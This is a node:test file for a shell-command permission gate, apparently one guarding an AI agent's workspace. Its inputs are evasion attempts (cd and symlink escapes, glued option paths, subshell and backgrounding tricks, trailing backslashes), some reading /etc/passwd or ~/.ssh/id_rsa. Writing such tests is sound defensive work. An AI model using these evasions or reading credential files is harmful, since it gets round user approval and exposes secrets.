    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([OUTSIDE]) })
    assert.equal(r.result, 'allow', `cd 逃逸后区内路径无人覆盖（paths=${JSON.stringify(r.paths)}）`)
    assert.equal(r.pending.length, 0)
  })

  it('E3 cd 逃逸但外部目录未被记住 ⇒ 仍弹，且只列真正未覆盖的 cd 目录', async () => {
    const cmd = `cd ${OUTSIDE} && cat ${path.join(WORKSPACE, 'notes.txt')}`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, '未授权的外部目录不得因区内路径被覆盖而放行')
    assert.equal(r.pending[0].askReason, 'shape:cwd-escape')
    assert.deepEqual(r.pending[0].paths, [OUTSIDE], '区内路径已被工作区档覆盖，面板不应再列它')
  })

  it('E4 cd <未记住的外部目录> 后 sed 相对路径 ⇒ ask（安全边界保持）', async () => {
    const cmd = `cd ${OUTSIDE} 2>/dev/null && sed -n 1,5p lib/index.js`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `cd 逃逸目录未授权时必须询问（paths=${JSON.stringify(r.paths)}）`)
  })

  it('E5 askReason 归因：有路径被覆盖 ⇒ paths-partial（tier-miss 分支已撤回，真实链路不可达）', () => {
    const askReasonOf = new Function(
      `${slice('const askReasonOf = (verdict, reqPathsIn, commandTextIn, isExec) => {', '\n    }', 'askReasonOf')}\nreturn askReasonOf`,
    )()
    assert.equal(
      askReasonOf({ covered: ['/ws/a.txt'], uncovered: ['/ws/b.txt'] }, ['/ws/a.txt', '/ws/b.txt'], 'cmd', true),
      'paths-partial',
      '半覆盖时维持既有归因（shapeGate 优先；工作区档会覆盖全部区内路径 ⇒ 真正的 tier-miss 不可达）',
    )
    assert.equal(
      askReasonOf({ covered: [], uncovered: ['/ext/a'] }, ['/ext/a'], 'cmd', true),
      'no-workspace-cover',
      '没有任何覆盖时不得报 paths-partial',
    )
  })

  it('U4 cwd 不匹配的规则不参与并集（不得跨项目借覆盖）⇒ 仍弹', async () => {
    const cmd = `cat ${path.join(OUTSIDE, 'secret.txt')}`
    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([OUTSIDE], path.join(os.tmpdir(), 'ws-other-cwd')) })
    assert.equal(r.pending.length, 1, '规则 cwd 与请求 cwd 不同时不得覆盖路径')
  })
})

// ────────────────────────────────────────────────────────────────────────────
// v0.7.29【终审 fail-closed】第一轮并集实现的 regression：形状闸门已经判出"落点
// 在工作区外"，但提取层**没收下**那个越界 token（`--file=` 前缀、通配符、失败的
// `cd` 折算…），于是并集只剩区内路径被覆盖 ⇒ 自动放行。下面每条命令在修复前都
// 实测 ALLOW 且无 pending，必须全部钉成 ASK。
// ────────────────────────────────────────────────────────────────────────────
describe('v0.7.29 终审 fail-closed：闸门失败不得靠"只覆盖了区内路径"放行', () => {
  const outsideName = path.basename(OUTSIDE)

  it('F1 `cp --target-directory=../<outside> notes.txt` ⇒ ask', async () => {
    const cmd = `cp --target-directory=../${outsideName} notes.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `--target-directory 的越界目标被吞后放行（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F2 `cat notes.txt ../<outside>/*.txt` ⇒ ask（通配符越界）', async () => {
    const cmd = `cat notes.txt ../${outsideName}/*.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `越界 glob 没进 paths 时不得凭区内路径放行（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F3 `cat --file=/etc/passwd` ⇒ ask（选项取值越界）', async () => {
    const cmd = 'cat --file=/etc/passwd'
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `--file= 的越界取值被当成区内相对路径（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F4 `cd <指向外部的软链> && cat ../x.txt` ⇒ ask（软链逃逸）', async (t) => {
    if (process.platform === 'win32') {
      t.skip('Windows 创建目录软链需要开发者模式/管理员权限，本用例不具可移植性')
      return
    }
    const link = path.join(WORKSPACE, 'link-out')
    try { symlinkSync(OUTSIDE, link, 'dir') } catch (err) {
      // 显式跳过：静默 return 会被 CI 记成通过，掩盖平台能力缺失。
      t.skip(`平台不支持软链：${err && err.message ? err.message : err}`)
      return
    }
    const cmd = 'cd link-out && cat ../x.txt'
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `cd 软链逃逸后相对路径落点被判成工作区内（paths=${JSON.stringify(r.paths)}）`)
  })

  // v0.7.31 终审 Blocker A：软链目标（OUTSIDE）已被会话规则记住时，旧实现按字面
  // `WS/link-out/../x.txt = WS/x.txt` 认为落在工作区内 ⇒ 自动放行；真实 bash 读的是
  // `OUTSIDE/../x.txt`（= 工作区父目录，未授权）。物理真身解析后必须 ask。
  it('F4b `cd <软链+外部目录已记住> && cat ../x.txt` ⇒ ask（链外父级仍未授权）', async (t) => {
    if (process.platform === 'win32') {
      t.skip('Windows 目录软链不可移植')
      return
    }
    const link = path.join(WORKSPACE, 'link-out-auth')
    try { symlinkSync(OUTSIDE, link, 'dir') } catch (err) {
      t.skip(`平台不支持软链：${err && err.message ? err.message : err}`)
      return
    }
    const cmd = `cd ${path.join(WORKSPACE, 'link-out-auth')} && cat ../x.txt`
    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([OUTSIDE]) })
    assert.equal(r.pending.length, 1, `软链目标已授权不等于链外父级已授权（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F4c `cd ./link-out && cat ../x.txt`（相对软链 + 目标已授权）⇒ ask', async (t) => {
    if (process.platform === 'win32') {
      t.skip('Windows 目录软链不可移植')
      return
    }
    const link = path.join(WORKSPACE, 'link-dot')
    try { symlinkSync(OUTSIDE, link, 'dir') } catch (err) {
      t.skip(`平台不支持软链：${err && err.message ? err.message : err}`)
      return
    }
    const cmd = 'cd ./link-dot && cat ../x.txt'
    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([OUTSIDE]) })
    assert.equal(r.pending.length, 1, `相对软链同样按物理落点判定（paths=${JSON.stringify(r.paths)}）`)
  })

  // v0.7.31 终审 Blocker B：`cd A/OUT > ../y.txt` 的重定向在 cd **执行前**按旧目录解析。
  // 旧实现按 cd 后目录解析成 `A/y.txt`（被 [A] 规则覆盖），真实写目标是工作区父级 ⇒ ask。
  it('F4d `cd <已授权 A 下的 OUT> > ../y.txt && cat <WS>/notes.txt` ⇒ ask（写目标按 cd 前目录）', async () => {
    const auth = mkdtempSync(path.join(os.tmpdir(), 'ws-auth-'))
    const out = path.join(auth, 'OUT')
    mkdirSync(out)
    const cmd = `cd ${out} > ../y.txt && cat ${path.join(WORKSPACE, 'notes.txt')}`
    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([auth]) })
    assert.equal(r.pending.length, 1, `cd 段重定向的真实写目标未进入请求路径（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F5 `cd missing; cat ../<outside>/secret.txt` ⇒ ask（cd 失败不得拿失败目标当基准）', async () => {
    const cmd = `cd missing; cat ../${outsideName}/secret.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `失败的 cd 被折算成基准，越界路径被伪装成区内（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F6 `cd sub extra; cat ../<outside>/secret.txt` ⇒ ask（多余操作数 ⇒ cd 失败）', async () => {
    const cmd = `cd sub extra; cat ../${outsideName}/secret.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `cd 多操作数在 shell 里失败，不得用它折算相对路径（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F7 Windows 盘符路径 `cat C:\\Users\\x` ⇒ ask（分录不得按 `:` 切掉盘符）', async () => {
    const cmd = 'cat C:\\Users\\x'
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `盘符被切成 \\Users\\x 后绕过授权（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F8 Windows 反斜杠相对越界 `cat ..\\outside\\f` ⇒ ask', async () => {
    const cmd = 'cat ..\\outside\\f'
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `POSIX 宿主上反斜杠被当成普通字符，形状闸门误判为区内（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F9 平台感知：win32 下反斜杠是分隔符，POSIX 下不是（辅助函数口径）', () => {
    assert.equal(hasPathSeparator('..\\outside\\f', 'win32'), true, 'win32 必须把 \\ 当分隔符')
    assert.equal(hasPathSeparator('..\\outside\\f', 'linux'), false, 'POSIX 下 \\ 是转义符')
    assert.equal(hasPathSeparator('C:\\Users\\x', 'linux'), true, '盘符形态在任何平台都按 Windows 路径识别')
    assert.equal(hasPathSeparator('a/b', 'linux'), true, '/ 恒为分隔符')
  })

  it('F10 cd 目标不存在 ⇒ resolveCdDir 返回 null（不折算）', async () => {
    assert.equal(resolveCdDir(WORKSPACE, 'missing'), null, '不存在的目录不得作为生效目录')
    assert.equal(resolveCdDir(WORKSPACE, 'notes.txt'), null, '文件不是目录，不得作为生效目录')
    assert.equal(resolveCdDir(WORKSPACE, 'sub'), path.join(WORKSPACE, 'sub'), '存在的子目录正常折算')
  })

  // v0.7.29 第二轮终审：`|` / `&` 是子 shell 边界，段首 cd 不得延续到后续段。
  for (const [label, sep] of [['F11', '|'], ['F12', '&']]) {
    it(`${label} \`cd sub ${sep} cat ../<outside>/secret.txt\` ⇒ ask（cd 不得跨子 shell 延续）`, async () => {
      const cmd = `cd sub ${sep} cat ../${outsideName}/secret.txt`
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 1, `${sep} 右侧被错误地按 sub 解析成区内路径（paths=${JSON.stringify(r.paths)}）`)
    })
  }

  it('F13 chmod 000 的目录不可进入 ⇒ cd 失败 fail-closed ⇒ ask', async (t) => {
    if (process.platform === 'win32') {
      t.skip('Windows 无 POSIX 执行位，chmod 000 / X_OK 语义不适用')
      return
    }
    const locked = path.join(WORKSPACE, 'locked-dir')
    mkdirSync(locked)
    chmodSync(locked, 0o000)
    try {
      if (process.getuid && process.getuid() === 0) {
        t.skip('root 不受目录权限限制，无法复现 EACCES')
        return
      }
      const cmd = 'cd locked-dir; cat ../notes.txt'
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 1, `不可进入目录仍被折算成生效目录（paths=${JSON.stringify(r.paths)}）`)
      assert.equal(resolveCdDir(WORKSPACE, 'locked-dir'), null, 'X_OK 未通过时不得折算')
    } finally {
      chmodSync(locked, 0o755)
    }
  })

  // v0.7.28 起既有漏洞：粘连短选项的后缀路径被整条 token resolve 成区内假路径。
  for (const [label, cmd] of [
    ['F14', `tar -cf../${outsideName}/out.tar notes.txt`],
    ['F15', `gcc -o../${outsideName}/a.out x.c`],
    ['F16', `cp -t../${outsideName} notes.txt`],
  ]) {
    it(`${label} 粘连短选项 \`${cmd}\` ⇒ ask`, async () => {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 1, `短选项后缀越界被当成区内路径（paths=${JSON.stringify(r.paths)}）`)
    })
  }

  // v0.7.29 主要项：叠加一条"工作区宽"授权规则后，F1/F3 仍不得放行。
  it('F17 F1 + seedDirs([WORKSPACE]) ⇒ 仍 ask（宽规则不得洗白越界选项值）', async () => {
    const cmd = `cp --target-directory=../${outsideName} notes.txt`
    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([WORKSPACE]) })
    assert.equal(r.pending.length, 1, `工作区宽规则把越界的 --target-directory 洗白了（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F18 F3 + seedDirs([WORKSPACE]) ⇒ 仍 ask', async () => {
    const cmd = 'cat --file=/etc/passwd'
    const r = await run(cmd, execFrame(cmd), { seed: seedDirs([WORKSPACE]) })
    assert.equal(r.pending.length, 1, `工作区宽规则把 --file=/etc/passwd 洗白了（paths=${JSON.stringify(r.paths)}）`)
  })

  it('F19 原始现场：`cd <console> && grep … server/`（console 在 disk allowlist）⇒ tier=disk', async () => {
    const consoleDir = mkdtempSync(path.join(os.tmpdir(), 'ws-console-'))
    mkdirSync(path.join(consoleDir, 'server', 'service', 'app'), { recursive: true })
    writeFileSync(path.join(consoleDir, 'server', 'service', 'app', 'x.go'), 'x\n')
    try {
      const cmd = `cd ${consoleDir} && grep -rn "func useAicalc" server/service/app/`
      const r = await run(cmd, execFrame(cmd), { userRules: [{ cwd: WORKSPACE, paths: [consoleDir] }] })
      assert.equal(r.result, 'allow', `授权目录场景仍弹窗（paths=${JSON.stringify(r.paths)}）`)
      assert.equal(r.pending.length, 0)
      assert.ok(r.logs.some((l) => l.includes('命中用户落盘白名单')), `归因应为 disk 档，实际日志：${JSON.stringify(r.logs)}`)
    } finally {
      rmSync(consoleDir, { recursive: true, force: true })
    }
  })

  it('F21 无 session cwd 时绝对 cd 仍折算（与注释/CHANGELOG 一致）', () => {
    const frame = { kind: 'execute', rawInput: { command: `cd ${OUTSIDE} && grep -rn x secret.txt` } }
    assert.equal(executeScopeOf(frame).cwd, OUTSIDE, '绝对 cd 不依赖 session cwd')
    assert.ok(
      extractPaths(frame).includes(path.join(OUTSIDE, 'secret.txt')),
      'cd 之后的相对路径应落在绝对 cd 目标下（而不是被静默跳过）',
    )
  })

  it('F22 `cd sub && echo a & cat ../<outside>/x` ⇒ ask（整条 AND-OR 列表后台化）', async () => {
    const cmd = `cd sub && echo a & cat ../${outsideName}/secret.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `& 前的整条列表仍在后台子 shell，cd 不得提交（paths=${JSON.stringify(r.paths)}）`)
  })

  // v0.7.29 第三轮：`=` 不再是"无条件取最后一个 = 之后"，而是按选项/普通路径区分。
  for (const cmd of [
    'cat /etc/a=b.txt',
    'cat --file=/etc/a=b',
    `gcc -o../${outsideName}/a=b x.c`,
    `cp -t../${outsideName}=1 notes.txt`,
    `tar -cf../${outsideName}=1/x.tar notes.txt`,
  ]) {
    it(`F23 路径中的 = 不得吞掉越界（\`${cmd}\`）⇒ ask`, async () => {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 1, `= 解析吞掉了越界路径（paths=${JSON.stringify(r.paths)}）`)
    })
  }

  it('F24 `cdk deploy` 不是 cd（词边界）⇒ 工作区内 allow', async () => {
    const r = await run('cdk deploy')
    assert.equal(r.result, 'allow', `cdk 被误判成 cd-invalid（paths=${JSON.stringify(r.paths)}）`)
    assert.equal(r.pending.length, 0)
  })

  it('F25 `cd sub 2>/dev/null && ls` / `cd -P sub && ls` 仍是合法 cd ⇒ allow', async () => {
    for (const cmd of ['cd sub 2>/dev/null && ls', 'cd -P sub && ls', 'cd sub >/dev/null && ls']) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.result, 'allow', `${cmd} 被误判成 cd-invalid（paths=${JSON.stringify(r.paths)}）`)
      assert.equal(r.pending.length, 0)
    }
  })

  it('F26 引号内转义/正则文本不是路径 ⇒ 工作区内 allow', async () => {
    for (const cmd of ['grep -rn "foo\\|bar" lib', "sed 's/a\\|b/x/p'"]) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 0, `${cmd} 被当成不可判路径而误弹（paths=${JSON.stringify(r.paths)}）`)
    }
  })

  it('F27 裸 `..` 操作数进判定：`ls ..` ⇒ ask，`ls .` ⇒ allow', async () => {
    const up = await run('ls ..', execFrame('ls ..'))
    assert.equal(up.pending.length, 1, `裸 .. 未被识别（HEAD 漏判）；paths=${JSON.stringify(up.paths)}`)
    const dot = await run('ls .', execFrame('ls .'))
    assert.equal(dot.result, 'allow', `裸 . 落在工作区内应放行（paths=${JSON.stringify(dot.paths)}）`)
  })

  it('F28 `&&` 后换行续行仍属后台列表 ⇒ ask（整条列表 & 结尾）', async () => {
    const cmd = `cd sub &&\ntrue & cat ../${outsideName}/secret.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `续行后的 & 列表未识别（result=${r.result}, paths=${JSON.stringify(r.paths)}）`)
  })

  it('F29 `||` / `|` 后换行续行保持列表/管道语义，cd 不提交主 shell ⇒ ask', async () => {
    for (const cmd of [
      `cd sub ||\ntrue & cat ../${outsideName}/secret.txt`,
      `true |\ncd sub && cat ../${outsideName}/secret.txt`,
    ]) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 1, `续行分隔符语义丢失（${cmd} => ${r.result}, paths=${JSON.stringify(r.paths)}）`)
    }
  })

  it('F30 粘连短选项的裸 `..` 也是路径客体 ⇒ ask', async () => {
    for (const cmd of [
      'cp -t.. CHANGELOG.md',
      'make -C.. -n install',
      'git -C.. status',
      'tar -C.. -cf out.tar CHANGELOG.md',
    ]) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(r.pending.length, 1, `-C.. / -t.. 未被识别（${cmd} => ${r.result}, paths=${JSON.stringify(r.paths)}）`)
    }
  })

  it('F31 `|&` 按管道处理，不得当成后台 `&` 列表边界 ⇒ ask（不依赖 lastpipe）', async () => {
    const cmd = `true |& cd sub && cat ../${outsideName}/secret.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `|& 被拆成 | + &（result=${r.result}, paths=${JSON.stringify(r.paths)}）`)
  })

  it('F32 `mkdir -p newdir && cd newdir && …` 保守 ASK（钉住已知取舍）', async () => {
    const cmd = 'mkdir -p brand-new-dir && cd brand-new-dir && cat x.txt'
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `新目录 cd 被静默折算（result=${r.result}, paths=${JSON.stringify(r.paths)}）`)
  })

  it('F34 `&` 后换行：A 仍在后台子 shell，cd 不提交 ⇒ ask', async () => {
    const cmd = `cd sub &\ncat ../${outsideName}/secret.txt`
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.pending.length, 1, `换行吞掉了 & 边界（result=${r.result}, paths=${JSON.stringify(r.paths)}）`)
  })

  it('F33 `cd sub &> /dev/null && cat ../x`：&> 是重定向，cd 生效 ⇒ allow', async () => {
    const cmd = 'cd sub &> /dev/null && cat ../notes.txt'
    const r = await run(cmd, execFrame(cmd))
    assert.equal(r.result, 'allow', `&> 被误切成后台（paths=${JSON.stringify(r.paths)}）`)
    assert.equal(r.pending.length, 0)
  })

  it('F20 isBackslashFragment 平台感知：只有裸词尾 `\\` 才是残片', () => {
    assert.equal(isBackslashFragment('NoteFromClearErr\\', 'linux'), true, 'POSIX 下裸词尾随反斜杠是转义残片')
    assert.equal(isBackslashFragment('dir\\', 'win32'), false, 'Windows 下 `dir\\` 是真实相对目录')
    assert.equal(isBackslashFragment('C:\\Users\\x\\', 'win32'), false, '盘符路径本来就不是残片')
    // v0.7.31【终审】：残片只认**裸词**；路径形态必须交给路径判定（否则 paths:[] ⇒ 自动放行）。
    assert.equal(isBackslashFragment('/etc/passwd\\', 'linux'), false, '含 / 的尾反斜杠是路径客体')
    assert.equal(isBackslashFragment('~/x\\', 'linux'), false, '~ 形态是路径客体')
    assert.equal(isBackslashFragment('../a/b\\', 'linux'), false, '结构化相对路径是路径客体')
    assert.equal(isBackslashFragment('..\\', 'linux'), false, '裸 .. + 尾反斜杠是结构化相对路径')
    assert.equal(isBackslashFragment('a\\b\\', 'linux'), false, '含多个 \\ 的不是裸词残片')
  })

  it('F35 路径形态的尾 `\\` 不得被当残片丢弃 ⇒ ask（终审 fail-open）', async () => {
    for (const cmd of [
      'cat /etc/passwd\\',
      'cat ~/.ssh/id_rsa\\',
      'head -1 ../agentmemory/Makefile\\',
      'ls /Library/Application\\ Support/',
    ]) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(
        r.pending.length,
        1,
        `路径形态的尾反斜杠被当残片丢弃 ⇒ 工作区档按"无路径"放行（${cmd} => ${r.result}, paths=${JSON.stringify(r.paths)}）`,
      )
    }
  })

  it('F36 注释行 / 反斜杠续行不得让 `&` 后台列表逃逸 ⇒ ask', async () => {
    for (const cmd of [
      `cd sub && # c\ntrue & cat ../${outsideName}/secret.txt`,
      `cd sub && \\\ntrue & cat ../${outsideName}/secret.txt`,
    ]) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(
        r.pending.length,
        1,
        `注释/续行让 cd 提交到主 shell（result=${r.result}, paths=${JSON.stringify(r.paths)}）`,
      )
    }
  })

  it('F37 多行子 shell / 花括号组里的 cd 不得写回主 shell ⇒ ask', async () => {
    for (const cmd of [
      `(\ncd sub\n); cat ../${outsideName}/secret.txt`,
      `{\ncd sub\n} | cat ../${outsideName}/secret.txt`,
      `cd sub && (\ntrue\n) & cat ../${outsideName}/secret.txt`,
    ]) {
      const r = await run(cmd, execFrame(cmd))
      assert.equal(
        r.pending.length,
        1,
        `分组内的 cd 被当成主 shell cd（result=${r.result}, paths=${JSON.stringify(r.paths)}）`,
      )
    }
  })
})

// 清理必须挂在 after 里：模块顶层的 rmSync 会在用例执行**之前**就删掉工作区
// （node:test 先收集用例再跑），表现为"路径提取不到 ⇒ 每条都弹窗"的假失败。
after(() => {
  rmSync(WORKSPACE, { recursive: true, force: true })
  rmSync(OUTSIDE, { recursive: true, force: true })
  rmSync(OUTSIDE2, { recursive: true, force: true })
  rmSync(NEST, { recursive: true, force: true })
})
